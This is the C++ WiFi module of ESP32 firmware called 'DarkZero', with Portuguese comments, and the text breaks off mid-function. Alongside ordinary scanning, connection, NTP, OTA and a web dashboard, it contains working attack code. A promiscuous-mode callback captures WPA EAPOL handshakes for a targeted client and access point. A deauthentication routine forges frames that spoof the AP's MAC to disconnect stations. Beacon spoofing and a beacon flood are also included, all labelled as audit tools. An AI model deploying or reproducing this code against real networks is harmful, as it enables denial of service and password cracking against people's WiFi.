#include "wifi_module.h"

#include <ArduinoOTA.h>
#include <LittleFS.h>
#include <WebServer.h>
#include <WiFiServer.h>
#include <esp_wifi.h>
#include <time.h>

#include "config.h"
#include "ir.h"
#include "nfc.h"

namespace {
bool initialized = false;
WiFiModule::WiFiMode currentMode = WiFiModule::WiFiMode::Off;
char configuredHostname[32] = {0};

struct HandshakeFrame {
    uint8_t data[256];
    size_t len;
    uint32_t timestamp;
};

HandshakeFrame capturedHandshakes[4];
uint8_t handshakeCount = 0;
uint8_t targetMacForHandshake[6] = {0};
uint8_t apMacForHandshake[6] = {0};
uint8_t handshakeChannel = 1;
bool handshakeComplete = false;
unsigned long handshakeDeadline = 0;

struct OuiEntry {
    const char *prefix;
    const char *vendor;
};

constexpr OuiEntry OUI_TABLE[] = {
    {"00:00:00", "Xerox"},
    {"00:0C:29", "VMware"},
    {"00:1A:79", "Samsung"},
    {"00:1E:58", "Apple"},
    {"00:22:43", "Intel"},
    {"00:26:08", "Nokia"},
    {"00:50:F2", "Wi-Fi Alliance"},
    {"00:50:B6", "Broadcom"},
    {"00:90:4C", "Realtek"},
    {"00:A0:57", "Cisco"},
    {"00:D0:41", "3Com"},
    {"04:CF:8C", "Cisco"},
    {"08:3A:88", "Juniper"},
    {"0C:8D:77", "Intel"},
    {"10:0D:7F", "Qualcomm"},
    {"14:CC:20", "TP-Link"},
    {"18:3B:D2", "Belkin"},
    {"1C:3B:F3", "Netgear"},
    {"20:54:76", "Sony"},
    {"24:4B:FE", "Samsung"},
    {"28:C2:DD", "TP-Link"},
    {"2C:54:CF", "Cisco"},
    {"30:B5:C2", "TP-Link"},
    {"34:4D:F7", "LG"},
    {"38:72:C0", "Comtrend"},
    {"3C:46:D8", "TP-Link"},
    {"40:B0:FA", "Apple"},
    {"44:D9:E7", "Campbell"},
    {"48:8F:5A", "Cisco"},
    {"4C:32:75", "Apple"},
    {"50:67:F0", "Cisco"},
    {"54:A6:16", "Banana Pi"},
    {"58:BF:EA", "Intel"},
    {"5C:CF:7F", "Espressif"},
    {"60:01:94", "Espressif"},
    {"64:16:7F", "Cisco"},
    {"68:A8:6D", "Apple"},
    {"6C:40:08", "Apple"},
    {"70:B3:D5", "TP-Link"},
    {"74:DA:38", "Tenda"},
    {"78:8A:20", "Apple"},
    {"7C:B2:7D", "Samsung"},
    {"80:3F:5D", "Wistron"},
    {"84:D6:D0", "Dell"},
    {"88:63:DF", "Apple"},
    {"8C:85:90", "Apple"},
    {"90:9F:33", "Espressif"},
    {"94:B8:6D", "Apple"},
    {"98:48:27", "Intel"},
    {"9C:65:B0", "Accton"},
    {"A0:20:A6", "Espressif"},
    {"A4:CF:12", "Intel"},
    {"AC:84:C6", "AVM"},
    {"B0:95:75", "Intel"},
    {"B8:27:EB", "Raspberry Pi"},
    {"BC:DD:C2", "Intel"},
    {"C4:4F:33", "Nokia"},
    {"C8:3A:6B", "Tenda"},
    {"CC:46:D6", "Cisco"},
    {"D8:96:85", "Apple"},
    {"DC:A6:32", "Beijing"},
    {"E0:60:67", "Cisco"},
    {"E4:5F:01", "Samsung"},
    {"E8:94:F6", "TP-Link"},
    {"EC:1A:59", "Google"},
    {"F0:9F:C2", "Microchip"},
    {"F4:5C:89", "Apple"},
    {"F8:1A:67", "TP-Link"},
    {"FC:EC:DA", "Espressif"},
};

String ouiForMac(const uint8_t *mac) {
    if (mac == nullptr) {
        return "Unknown";
    }

    String prefix = WiFiModule::WiFi::macToString(mac).substring(0, 8);
    for (const OuiEntry &entry : OUI_TABLE) {
        if (prefix.equalsIgnoreCase(entry.prefix)) {
            return entry.vendor;
        }
    }

    return "Unknown";
}

WiFiMode_t toEspMode(WiFiModule::WiFiMode mode) {
    switch (mode) {
    case WiFiModule::WiFiMode::Station:
        return WIFI_MODE_STA;
    case WiFiModule::WiFiMode::AP:
        return WIFI_MODE_AP;
    case WiFiModule::WiFiMode::APStation:
        return WIFI_MODE_APSTA;
    case WiFiModule::WiFiMode::Off:
    default:
        return WIFI_MODE_NULL;
    }
}

void printProgressDot() {
    Serial.print(".");
}

bool ensureLittleFS() {
    if (LittleFS.begin()) {
        return true;
    }

    Serial.println("WiFi: LittleFS mount failed");
    return false;
}

void addUniqueMac(uint8_t macs[8][6], uint8_t &count, const uint8_t *mac) {
    if (mac == nullptr || count >= 8) {
        return;
    }

    for (uint8_t i = 0; i < count; i++) {
        if (memcmp(macs[i], mac, 6) == 0) {
            return;
        }
    }

    memcpy(macs[count], mac, 6);
    count++;
}

String ssidFromProbe(const uint8_t *payload, size_t len) {
    if (payload == nullptr || len < 26) {
        return String();
    }

    size_t offset = 24;
    while (offset + 2 <= len) {
        const uint8_t tagId = payload[offset];
        const uint8_t tagLen = payload[offset + 1];
        offset += 2;

        if (offset + tagLen > len) {
            break;
        }

        if (tagId == 0) {
            return String(reinterpret_cast<const char *>(payload + offset), tagLen);
        }

        offset += tagLen;
    }

    return String();
}

void parse80211Addresses(const uint8_t *payload, const uint8_t *&src, const uint8_t *&dst,
                         const uint8_t *&bssid) {
    const bool toDs = (payload[1] & 0x01) != 0;
    const bool fromDs = (payload[1] & 0x02) != 0;

    if (!toDs && !fromDs) {
        dst = payload + 4;
        src = payload + 10;
        bssid = payload + 16;
        return;
    }

    if (toDs && !fromDs) {
        bssid = payload + 4;
        src = payload + 10;
        dst = payload + 16;
        return;
    }

    if (!toDs && fromDs) {
        dst = payload + 4;
        bssid = payload + 10;
        src = payload + 16;
        return;
    }

    dst = payload + 4;
    src = payload + 10;
    bssid = payload + 16;
}

uint8_t uniqueMacStorage[8][6] = {{0}};
uint8_t uniqueMacCount = 0;
WiFiModule::SnifferStats activeStats{};
unsigned long lastPromiscuousPrintMs = 0;

void promiscuousCallback(void *buffer, wifi_promiscuous_pkt_type_t type) {
    wifi_promiscuous_pkt_t *packet = static_cast<wifi_promiscuous_pkt_t *>(buffer);
    if (packet == nullptr || packet->payload == nullptr) {
        return;
    }

    const int frameLen = packet->rx_ctrl.sig_len;
    if (frameLen < 24) {
        return;
    }

    const uint8_t *payload = packet->payload;
    const uint8_t frameType = static_cast<uint8_t>(type);
    const uint8_t subType = (payload[0] & 0xF0) >> 4;

    activeStats.totalFrames++;
    switch (frameType) {
    case 0:
        activeStats.managementFrames++;
        break;
    case 1:
        activeStats.controlFrames++;
        break;
    case 2:
        activeStats.dataFrames++;
        break;
    default:
        activeStats.otherFrames++;
        break;
    }

    activeStats.averageRssi += packet->rx_ctrl.rssi;

    const uint8_t *src = nullptr;
    const uint8_t *dst = nullptr;
    const uint8_t *bssid = nullptr;
    parse80211Addresses(payload, src, dst, bssid);
    addUniqueMac(uniqueMacStorage, uniqueMacCount, src);

    if (handshakeCount < 4 && handshakeChannel == packet->rx_ctrl.channel) {
        if (frameLen >= 30 && payload[0] == 0x88 && payload[1] == 0x8E) {
            bool matchSrc = memcmp(src, targetMacForHandshake, 6) == 0;
            bool matchDst = memcmp(dst, targetMacForHandshake, 6) == 0;
            bool matchApSrc = memcmp(src, apMacForHandshake, 6) == 0;
            bool matchApDst = memcmp(dst, apMacForHandshake, 6) == 0;

            if ((matchSrc && matchApDst) || (matchDst && matchApSrc)) {
                if (frameLen < 256) {
                    capturedHandshakes[handshakeCount].len = frameLen;
                    capturedHandshakes[handshakeCount].timestamp = millis();
                    memcpy(capturedHandshakes[handshakeCount].data, payload, frameLen);
                    handshakeCount++;
                    Serial.printf("WiFi: handshake frame %u capturado len=%d\n", handshakeCount, frameLen);

                    if (handshakeCount >= 4) {
                        handshakeComplete = true;
                        Serial.println("WiFi: handshake completo (4 frames EAPOL)");
                    }
                }
            }
        }
    }

    const unsigned long now = millis();
    if (now - lastPromiscuousPrintMs < 1000) {
        return;
    }

    lastPromiscuousPrintMs = now;
    Serial.printf("WiFi sniffer: type=%s(%u) subtype=%u rssi=%d ch=%u src=%s dst=%s bssid=%s\n",
                  WiFiModule::WiFi::frameTypeName(frameType), frameType, subType, packet->rx_ctrl.rssi,
                  packet->rx_ctrl.channel, WiFiModule::WiFi::macToString(src).c_str(),
                  WiFiModule::WiFi::macToString(dst).c_str(), WiFiModule::WiFi::macToString(bssid).c_str());
}

const char *dashboardHtml() {
    return R"HTML(
<!doctype html>
<html lang="pt-BR">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <meta http-equiv="refresh" content="10">
  <title>DarkZero WiFi</title>
  <style>
    body { font-family: sans-serif; margin: 2rem; background: #111; color: #eee; }
    a, button { color: #111; background: #7dd3fc; border: 0; padding: .5rem .8rem; text-decoration: none; border-radius: .35rem; }
    pre { background: #000; padding: 1rem; border-radius: .5rem; overflow: auto; }
  </style>
</head>
<body>
  <h1>DarkZero</h1>
  <p>Dashboard local do firmware ESP32.</p>
  <h2>Status</h2>
  <pre id="status">Carregando...</pre>
  <h2>Acoes</h2>
  <p><a href="/api/wifi/scan">Scan WiFi</a> <a href="/api/nfc/scan">Scan NFC</a></p>
  <form action="/api/ir/send" method="post">
    <label>Address <input name="address" value="0"></label>
    <label>Command <input name="command" value="0"></label>
    <button type="submit">Enviar IR</button>
  </form>
  <script>
    fetch('/api/status').then(r => r.text()).then(t => document.getElementById('status').textContent = t);
  </script>
</body>
</html>
)HTML";
}

} // namespace

namespace WiFiModule {

bool WiFi::initialized = false;
WiFiMode WiFi::currentMode = WiFiMode::Off;
char WiFi::configuredHostname[32] = {0};

void WiFi::init(WiFiMode mode) {
    setHostname(configuredHostname);
    ::WiFi.mode(toEspMode(mode));
    currentMode = mode;
    initialized = true;

    Serial.printf("WiFi: iniciado como %s hostname=%s\n", authModeToString(AuthMode::Open), configuredHostname);
    Serial.printf("WiFi: mode=%u\n", static_cast<uint8_t>(mode));
}

int WiFi::scan() {
    if (!initialized) {
        init(WiFiMode::Station);
    }

    Serial.println("WiFi: escaneando redes 2.4GHz...");
    const int count = ::WiFi.scanNetworks();
    if (count <= 0) {
        Serial.println("WiFi: nenhuma rede encontrada");
        return count;
    }

    Serial.printf("WiFi: %d rede(s) encontrada(s)\n", count);
    Serial.println("SSID | BSSID | RSSI | CH | AUTH | OUI");
    for (int i = 0; i < count; i++) {
        const uint8_t *bssid = ::WiFi.BSSID(i);
        const String oui = getOuiVendor(bssid);
        Serial.printf("%-24s | %s | %4d dBm | %2d | %-12s | %s\n", ::WiFi.SSID(i).c_str(),
                      macToString(bssid).c_str(), ::WiFi.RSSI(i), ::WiFi.channel(i),
                      authModeToString(static_cast<AuthMode>(::WiFi.encryptionType(i))), oui.c_str());
    }

    return count;
}

bool WiFi::connect(const char *ssid, const char *password, uint32_t timeoutMs) {
    if (ssid == nullptr || ssid[0] == '\0') {
        Serial.println("WiFi: SSID invalido");
        return false;
    }

    init(WiFiMode::Station);
    Serial.printf("WiFi: conectando a '%s' timeout=%lums\n", ssid, timeoutMs);
    ::WiFi.begin(ssid, password == nullptr ? "" : password);

    const unsigned long deadline = millis() + timeoutMs;
    unsigned long lastDotMs = 0;
    while (::WiFi.status() != WL_CONNECTED && millis() < deadline) {
        if (millis() - lastDotMs >= 500) {
            printProgressDot();
            lastDotMs = millis();
        }
        delay(100);
    }

    if (::WiFi.status() == WL_CONNECTED) {
        Serial.println(" CONNECTED");
        printStatus();
        return true;
    }

    Serial.println(" FAILED");
    Serial.printf("WiFi: falha ao conectar status=%d\n", ::WiFi.status());
    return false;
}

bool WiFi::setStation(const char *ssid, const char *password, uint32_t timeoutMs) {
    return connect(ssid, password, timeoutMs);
}

bool WiFi::startAP(const char *ssid, const char *password, int channel, int maxConnections) {
    if (ssid == nullptr || ssid[0] == '\0') {
        Serial.println("WiFi: SSID do AP invalido");
        return false;
    }

    init(WiFiMode::AP);
    Serial.printf("WiFi: iniciando AP '%s' canal=%d\n", ssid, channel);
    const bool ok = ::WiFi.softAP(ssid, password == nullptr ? "" : password, channel, 0, maxConnections);
    if (!ok) {
        Serial.println("WiFi: falha ao iniciar AP");
        return false;
    }

    Serial.printf("WiFi: AP IP=%s\n", ::WiFi.softAPIP().toString().c_str());
    return true;
}

bool WiFi::startApStation(const char *apSsid, const char *apPass, const char *staSsid, const char *staPass,
                          uint32_t timeoutMs) {
    if (apSsid == nullptr || apSsid[0] == '\0' || staSsid == nullptr || staSsid[0] == '\0') {
        Serial.println("WiFi: SSID do AP+Station invalido");
        return false;
    }

    init(WiFiMode::APStation);
    const bool apOk = ::WiFi.softAP(apSsid, apPass == nullptr ? "" : apPass, 6, 0, 4);
    if (!apOk) {
        Serial.println("WiFi: falha ao iniciar AP");
        return false;
    }

    ::WiFi.begin(staSsid, staPass == nullptr ? "" : staPass);
    const unsigned long deadline = millis() + timeoutMs;
    while (::WiFi.status() != WL_CONNECTED && millis() < deadline) {
        printProgressDot();
        delay(500);
    }

    if (::WiFi.status() == WL_CONNECTED) {
        Serial.println(" CONNECTED");
    } else {
        Serial.println(" AP_OK STA_FAILED");
    }

    Serial.printf("WiFi: AP IP=%s STA IP=%s\n", ::WiFi.softAPIP().toString().c_str(),
                  ::WiFi.localIP().toString().c_str());
    return true;
}

bool WiFi::startMonitor() {
    init(WiFiMode::Monitor);
    Serial.println("WiFi: modo monitor/promiscuous iniciado");
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(promiscuousCallback);
    esp_wifi_set_channel(1, WIFI_SECOND_CHAN_NONE);
    return true;
}

SnifferStats WiFi::sniff(uint8_t channel, uint32_t durationMs) {
    if (channel == 0 || channel > 13) {
        Serial.println("WiFi: canal invalido para sniffer");
        return SnifferStats{};
    }

    startMonitor();
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);

    activeStats = SnifferStats{};
    uniqueMacCount = 0;
    memset(uniqueMacStorage, 0, sizeof(uniqueMacStorage));

    Serial.printf("WiFi: sniffing canal %u por %lums\n", channel, durationMs);
    const unsigned long deadline = millis() + durationMs;
    while (millis() < deadline) {
        delay(10);
    }

    if (activeStats.totalFrames > 0) {
        activeStats.averageRssi /= activeStats.totalFrames;
    }
    activeStats.uniqueMacCount = uniqueMacCount;

    Serial.printf("WiFi: sniff total=%lu mgmt=%lu ctrl=%lu data=%lu other=%lu avg_rssi=%ld macs=%u\n",
                  activeStats.totalFrames, activeStats.managementFrames, activeStats.controlFrames,
                  activeStats.dataFrames, activeStats.otherFrames, activeStats.averageRssi,
                  activeStats.uniqueMacCount);
    return activeStats;
}

int WiFi::scanChannel(uint8_t channel, uint32_t dwellMs) {
    if (channel == 0 || channel > 13) {
        Serial.println("WiFi: canal invalido para scan");
        return 0;
    }

    init(WiFiMode::Station);
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    Serial.printf("WiFi: scan canal %u\n", channel);
    const int count = ::WiFi.scanNetworks(false, false, false, dwellMs, channel);
    if (count <= 0) {
        Serial.println("WiFi: nenhuma rede no canal");
        return count;
    }

    Serial.println("CH | SSID | BSSID | RSSI | OUI");
    for (int i = 0; i < count; i++) {
        Serial.printf("%2u | %-24s | %s | %4d dBm | %s\n", channel, ::WiFi.SSID(i).c_str(),
                      macToString(::WiFi.BSSID(i)).c_str(), ::WiFi.RSSI(i),
                      getOuiVendor(::WiFi.BSSID(i)).c_str());
    }

    return count;
}

bool WiFi::sniffProbes(uint32_t durationMs) {
    startMonitor();

    Serial.printf("WiFi: aguardando Probe Requests por %lums\n", durationMs);
    const unsigned long deadline = millis() + durationMs;
    uint32_t probes = 0;
    while (millis() < deadline) {
        delay(100);
    }

    Serial.printf("WiFi: Probe Requests vistos: %lu (saida detalhada no callback)\n", probes);
    return true;
}

bool WiFi::syncNtp(int timezoneHours) {
    if (!initialized || ::WiFi.status() != WL_CONNECTED) {
        Serial.println("WiFi: conecte a uma rede antes de sincronizar NTP");
        return false;
    }

    configTime(timezoneHours * 3600L, 0, "pool.ntp.org", "time.nist.gov");
    Serial.println("WiFi: sincronizando NTP...");

    const unsigned long deadline = millis() + 10000;
    while (time(nullptr) < 1000000000 && millis() < deadline) {
        delay(500);
    }

    time_t now = time(nullptr);
    if (now < 1000000000) {
        Serial.println("WiFi: NTP falhou");
        return false;
    }

    struct tm timeInfo;
    localtime_r(&now, &timeInfo);
    Serial.printf("WiFi: NTP OK %04d-%02d-%02d %02d:%02d:%02d\n", timeInfo.tm_year + 1900,
                  timeInfo.tm_mon + 1, timeInfo.tm_mday, timeInfo.tm_hour, timeInfo.tm_min, timeInfo.tm_sec);
    return true;
}

bool WiFi::otaServer() {
    init(WiFiMode::Station);
    ArduinoOTA.setHostname(configuredHostname);
    ArduinoOTA.setPassword(WIFI_OTA_PASSWORD);

    ArduinoOTA.onStart([]() {
        Serial.println("OTA: inicio");
    });
    ArduinoOTA.onEnd([]() {
        Serial.println("OTA: fim");
    });
    ArduinoOTA.onProgress([](unsigned int progress, unsigned int total) {
        Serial.printf("OTA: progresso %u%%\n", (progress / (total / 100)));
    });
    ArduinoOTA.onError([](ota_error_t error) {
        Serial.printf("OTA: erro %u\n", error);
    });

    ArduinoOTA.begin();
    Serial.println("WiFi: servidor OTA iniciado");
    return true;
}

bool WiFi::telnetServer(uint16_t port) {
    WiFiServer server(port);
    server.begin();

    Serial.printf("WiFi: telnet ouvindo porta %u por 10s\n", port);
    const unsigned long deadline = millis() + 10000;
    while (millis() < deadline) {
        WiFiClient client = server.available();
        if (!client) {
            delay(50);
            continue;
        }

        client.println("DarkZero Telnet: W/U=sobe, S/D=desce, Enter=OK");
        while (client.available()) {
            client.write(client.read());
        }
        delay(10);
    }

    return true;
}

bool WiFi::autoConnect(const char *appName) {
    const char *ssid = appName == nullptr ? "DarkZero-Config" : appName;
    return startAP(ssid, nullptr, 6, 4);
}

bool WiFi::startWebServer(uint16_t port) {
    static WebServer *httpServer = nullptr;
    if (httpServer != nullptr) {
        delete httpServer;
        httpServer = nullptr;
    }

    httpServer = new WebServer(port);
    httpServer->on("/", HTTP_GET, []() {
        httpServer->send(200, "text/html; charset=utf-8", dashboardHtml());
    });

    httpServer->on("/api/status", HTTP_GET, []() {
        const WiFiStatusInfo status = getStatus();
        String json = "{";
        json += "\"hostname\":\"" + String(configuredHostname) + "\",";
        json += "\"wifi\":{";
        json += "\"connected\":" + String(status.connected ? "true" : "false") + ",";
        json += "\"ssid\":\"" + status.ssid + "\",";
        json += "\"localIp\":\"" + status.localIP.toString() + "\",";
        json += "\"gateway\":\"" + status.gatewayIP.toString() + "\",";
        json += "\"dns\":\"" + status.dnsIP1.toString() + "\"";
        json += "},";
        json += "\"ir\":{\"gpio\":" + String(IR_LED_PIN) + "},";
        json += "\"nfc\":{\"i2c\":\"0x" + String(OLED_ADDRESS, HEX) + "\"}";
        json += "}";
        httpServer->send(200, "application/json", json);
    });

    httpServer->on("/api/wifi/scan", HTTP_GET, []() {
        const int count = scan();
        String json = "[";
        for (int i = 0; i < count; i++) {
            if (i > 0) {
                json += ",";
            }
            json += "{\"ssid\":\"" + ::WiFi.SSID(i) + "\",\"rssi\":" + String(::WiFi.RSSI(i)) +
                    ",\"channel\":" + String(::WiFi.channel(i)) + "}";
        }
        json += "]";
        httpServer->send(200, "application/json", json);
    });

    httpServer->on("/api/nfc/scan", HTTP_POST, []() {
        const char *result = Nfc::scan();
        httpServer->send(200, "application/json", String("{\"result\":\"") + result + "\"}");
    });

    httpServer->on("/api/ir/send", HTTP_POST, []() {
        const uint8_t address = static_cast<uint8_t>(httpServer->arg("address").toInt());
        const uint8_t command = static_cast<uint8_t>(httpServer->arg("command").toInt());
        Ir::sendNec(address, command);
        httpServer->send(200, "application/json", "{\"sent\":true}");
    });

    httpServer->onNotFound([]() {
        httpServer->send(404, "text/plain", "DarkZero: rota nao encontrada");
    });

    httpServer->begin();
    Serial.printf("WiFi: servidor HTTP iniciado porta=%u\n", port);
    return true;
}

bool WiFi::serveFile(const char *path) {
    if (path == nullptr || !ensureLittleFS()) {
        return false;
    }

    File file = LittleFS.open(path, "r");
    if (!file) {
        Serial.printf("WiFi: arquivo nao encontrado: %s\n", path);
        return false;
    }

    Serial.printf("WiFi: servindo arquivo %s\n", path);
    while (file.available()) {
        Serial.write(file.read());
    }
    file.close();
    return true;
}

void WiFi::printStatus() {
    const WiFiStatusInfo status = getStatus();
    Serial.println("=== STATUS WIFI ===");
    Serial.printf("Hostname: %s\n", configuredHostname);
    Serial.printf("SSID: %s\n", status.ssid.length() > 0 ? status.ssid.c_str() : "-");
    Serial.printf("BSSID: %s\n", status.bssid.length() > 0 ? status.bssid.c_str() : "-");
    Serial.printf("IP local: %s\n", status.localIP.toString().c_str());
    Serial.printf("Gateway: %s\n", status.gatewayIP.toString().c_str());
    Serial.printf("Mascara: %s\n", status.subnetMask.toString().c_str());
    Serial.printf("DNS: %s\n", status.dnsIP1.toString().c_str());
    Serial.printf("RSSI: %d dBm\n", status.rssi);
    Serial.printf("Canal: %d\n", status.channel);
    Serial.printf("Conectado: %s\n", status.connected ? "sim" : "nao");
    Serial.println("===================");
}

WiFiStatusInfo WiFi::getStatus() {
    WiFiStatusInfo info{};
    info.ssid = ::WiFi.SSID();
    info.bssid = macToString(::WiFi.BSSID());
    info.localIP = ::WiFi.localIP();
    info.gatewayIP = ::WiFi.gatewayIP();
    info.subnetMask = ::WiFi.subnetMask();
    info.dnsIP1 = ::WiFi.dnsIP();
    info.dnsIP2 = ::WiFi.dnsIP(1);
    info.rssi = ::WiFi.RSSI();
    info.channel = ::WiFi.channel();
    info.mode = static_cast<WiFiMode>(::WiFi.getMode());
    info.connected = ::WiFi.status() == WL_CONNECTED;
    return info;
}

void WiFi::setHostname(const char *hostname) {
    if (hostname == nullptr || hostname[0] == '\0') {
        return;
    }

    snprintf(configuredHostname, sizeof(configuredHostname), "%s", hostname);
    ::WiFi.setHostname(configuredHostname);
}

void WiFi::disconnect() {
    ::WiFi.disconnect(true);
    esp_wifi_set_promiscuous(false);
    currentMode = WiFiMode::Off;
    initialized = false;
    Serial.println("WiFi: desconectado");
}

const char *WiFi::authModeToString(AuthMode auth) {
    switch (auth) {
    case AuthMode::Open:
        return "OPEN";
    case AuthMode::WEP:
        return "WEP";
    case AuthMode::WPA_PSK:
        return "WPA";
    case AuthMode::WPA2_PSK:
        return "WPA2";
    case AuthMode::WPA_WPA2_PSK:
        return "WPA/WPA2";
    case AuthMode::WPA2_ENTERPRISE:
        return "WPA2-ENT";
    case AuthMode::WPA3_PSK:
        return "WPA3";
    case AuthMode::WPA2_WPA3_PSK:
        return "WPA2/WPA3";
    case AuthMode::WAPI_PSK:
        return "WAPI";
    case AuthMode::Unknown:
    default:
        return "UNKNOWN";
    }
}

const char *WiFi::frameTypeName(uint8_t frameType) {
    switch (frameType) {
    case 0:
        return "Management";
    case 1:
        return "Control";
    case 2:
        return "Data";
    default:
        return "Other";
    }
}

String WiFi::macToString(const uint8_t *mac) {
    char buffer[18] = {0};
    if (mac == nullptr) {
        return String("-");
    }

    snprintf(buffer, sizeof(buffer), "%02X:%02X:%02X:%02X:%02X:%02X", mac[0], mac[1], mac[2], mac[3],
             mac[4], mac[5]);
    return String(buffer);
}

String WiFi::getOuiVendor(const uint8_t *mac) {
    return ouiForMac(mac);
}

// ============================================================
// Fase 2: Modo Beacon
// ============================================================

bool WiFi::sendBeacon(const char *ssid) {
    if (ssid == nullptr || ssid[0] == '\0') {
        Serial.println("WiFi: SSID invalido para beacon");
        return false;
    }

    init(WiFiMode::Monitor);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_channel(1, WIFI_SECOND_CHAN_NONE);

    uint8_t srcMac[6];
    ::WiFi.macAddress(srcMac);

    const uint8_t ssidLen = strlen(ssid);
    if (ssidLen > 32) {
        Serial.println("WiFi: SSID muito longo (max 32)");
        return false;
    }

    uint8_t frame[128] = {0};
    uint8_t *ptr = frame;

    *ptr++ = 0x80; // Frame Control: Type=Management (00), Subtype=Beacon (1000)
    *ptr++ = 0x00; // Flags
    *ptr++ = 0x00; *ptr++ = 0x00; // Duration
    memset(ptr, 0xFF, 6); ptr += 6; // Destination MAC: broadcast
    memcpy(ptr, srcMac, 6); ptr += 6; // Source MAC
    memcpy(ptr, srcMac, 6); ptr += 6; // BSSID
    *ptr++ = 0x00; *ptr++ = 0x00; // Sequence Control

    // Fixed parameters
    *ptr++ = 0x00; *ptr++ = 0x00; *ptr++ = 0x00; *ptr++ = 0x00;
    *ptr++ = 0x00; *ptr++ = 0x00; *ptr++ = 0x00; *ptr++ = 0x00; // Timestamp (8 bytes)
    *ptr++ = 0x64; *ptr++ = 0x00; // Beacon Interval: 100 TU (102.4ms)
    *ptr++ = 0x01; *ptr++ = 0x00; // Capability Info: ESS (bit 0)

    // Tag: SSID (tag 0)
    *ptr++ = 0x00; // Tag ID
    *ptr++ = ssidLen; // Tag Length
    memcpy(ptr, ssid, ssidLen); ptr += ssidLen;

    // Tag: Supported Rates (tag 1) - 1, 2, 5.5, 11 Mbps (basic rates)
    *ptr++ = 0x01;
    *ptr++ = 0x04;
    *ptr++ = 0x82; // 1 Mbps
    *ptr++ = 0x84; // 2 Mbps
    *ptr++ = 0x8B; // 5.5 Mbps
    *ptr++ = 0x96; // 11 Mbps

    // Tag: DS Parameter Set (tag 3) - Channel 1
    *ptr++ = 0x03;
    *ptr++ = 0x01;
    *ptr++ = 0x01;

    // Tag: TIM (tag 5) - empty
    *ptr++ = 0x05;
    *ptr++ = 0x04;
    *ptr++ = 0x00; *ptr++ = 0x01; *ptr++ = 0x00; *ptr++ = 0x00;

    size_t frameLen = ptr - frame;

    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, frame, frameLen, false);
    if (err == ESP_OK) {
        Serial.printf("WiFi: beacon enviado SSID='%s' len=%u\n", ssid, frameLen);
        return true;
    } else {
        Serial.printf("WiFi: falha ao enviar beacon err=%d\n", err);
        return false;
    }
}

// ============================================================
// Fase 3: Ferramentas de Auditoria
// ============================================================

bool WiFi::deauth(const uint8_t *targetMac, const uint8_t *apMac, uint32_t count, uint8_t reason) {
    if (apMac == nullptr) {
        Serial.println("WiFi: endereco MAC do AP invalido para deauth");
        return false;
    }

    if (count == 0 || count > 500) {
        Serial.println("WiFi: count invalido (1-500)");
        return false;
    }

    init(WiFiMode::Monitor);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_channel(1, WIFI_SECOND_CHAN_NONE);

    uint8_t srcMac[6];
    ::WiFi.macAddress(srcMac);

    uint8_t frame[64] = {0};
    uint8_t *ptr = frame;

    *ptr++ = 0xC0; // Frame Control: Type=Management (00), Subtype=Deauth (1100)
    *ptr++ = 0x00; // Flags
    *ptr++ = 0x00; *ptr++ = 0x00; // Duration

    if (targetMac == nullptr) {
        memset(ptr, 0xFF, 6); // Broadcast to all stations
    } else {
        memcpy(ptr, targetMac, 6); // Unicast to specific station
    }
    ptr += 6;

    memcpy(ptr, apMac, 6); ptr += 6; // Source MAC (AP)
    memcpy(ptr, apMac, 6); ptr += 6; // BSSID (AP)

    *ptr++ = 0x00; *ptr++ = 0x00; // Sequence Control
    *ptr++ = reason & 0xFF; *ptr++ = (reason >> 8) & 0xFF; // Reason Code

    size_t frameLen = ptr - frame;

    bool anySent = false;
    for (uint32_t i = 0; i < count; i++) {
        esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, frame, frameLen, false);
        if (err == ESP_OK) {
            anySent = true;
        } else {
            Serial.printf("WiFi: deauth %lu falhou err=%d\n", i + 1, err);
        }
        if (i < count - 1) {
            delay(10); // Rate limit: ~100 packets/sec max
        }
    }

    if (anySent) {
        Serial.printf("WiFi: deauth enviado target=%s ap=%s count=%lu reason=%u\n",
                      targetMac ? macToString(targetMac).c_str() : "broadcast",
                      macToString(apMac).c_str(), count, reason);
    }
    return anySent;
}

bool WiFi::beaconFlood(const char **ssidList, uint32_t count) {
    if (ssidList == nullptr || count == 0 || count > 1000) {
        Serial.println("WiFi: lista SSID invalida para beacon flood (1-1000)");
        return false;
    }

    init(WiFiMode::Monitor);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_channel(1, WIFI_SECOND_CHAN_NONE);

    uint8_t srcMac[6];
    ::WiFi.macAddress(srcMac);

    uint8_t frame[128] = {0};
    bool anySent = false;

    for (uint32_t idx = 0; idx < count; idx++) {
        const char *ssid = ssidList[idx];
        if (ssid == nullptr || ssid[0] == '\0') {
            continue;
        }

        const uint8_t ssidLen = strlen(ssid);
        if (ssidLen > 32) {
            continue;
        }

        memset(frame, 0, sizeof(frame));
        uint8_t *ptr = frame;

        *ptr++ = 0x80; // Beacon frame
        *ptr++ = 0x00;
        *ptr++ = 0x00; *ptr++ = 0x00;
        memset(ptr, 0xFF, 6); ptr += 6; // Broadcast
        memcpy(ptr, srcMac, 6); ptr += 6; // Source
        memcpy(ptr, srcMac, 6); ptr += 6; // BSSID
        *ptr++ = 0x00; *ptr++ = 0x00; // Seq

        // Fixed params
        *ptr++ = 0x00; *ptr++ = 0x00; *ptr++ = 0x00; *ptr++ = 0x00;
        *ptr++ = 0x00; *ptr++ = 0x00; *ptr++ = 0x00; *ptr++ = 0x00;
        *ptr++ = 0x64; *ptr++ = 0x00; // Beacon Interval
        *ptr++ = 0x01; *ptr++ = 0x00; // Capability: ESS

        // SSID tag
        *ptr++ = 0x00;
        *ptr++ = ssidLen;
        memcpy(ptr, ssid, ssidLen); ptr += ssidLen;

        // Supported Rates
        *ptr++ = 0x01; *ptr++ = 0x04;
        *ptr++ = 0x82; *ptr++ = 0x84; *ptr++ = 0x8B; *ptr++ = 0x96;

        // DS Parameter Set (channel 1)
        *ptr++ = 0x03; *ptr++ = 0x01; *ptr++ = 0x01;

        // TIM
        *ptr++ = 0x05; *ptr++ = 0x04;
        *ptr++ = 0x00; *ptr++ = 0x01; *ptr++ = 0x00; *ptr++ = 0x00;

        size_t frameLen = ptr - frame;
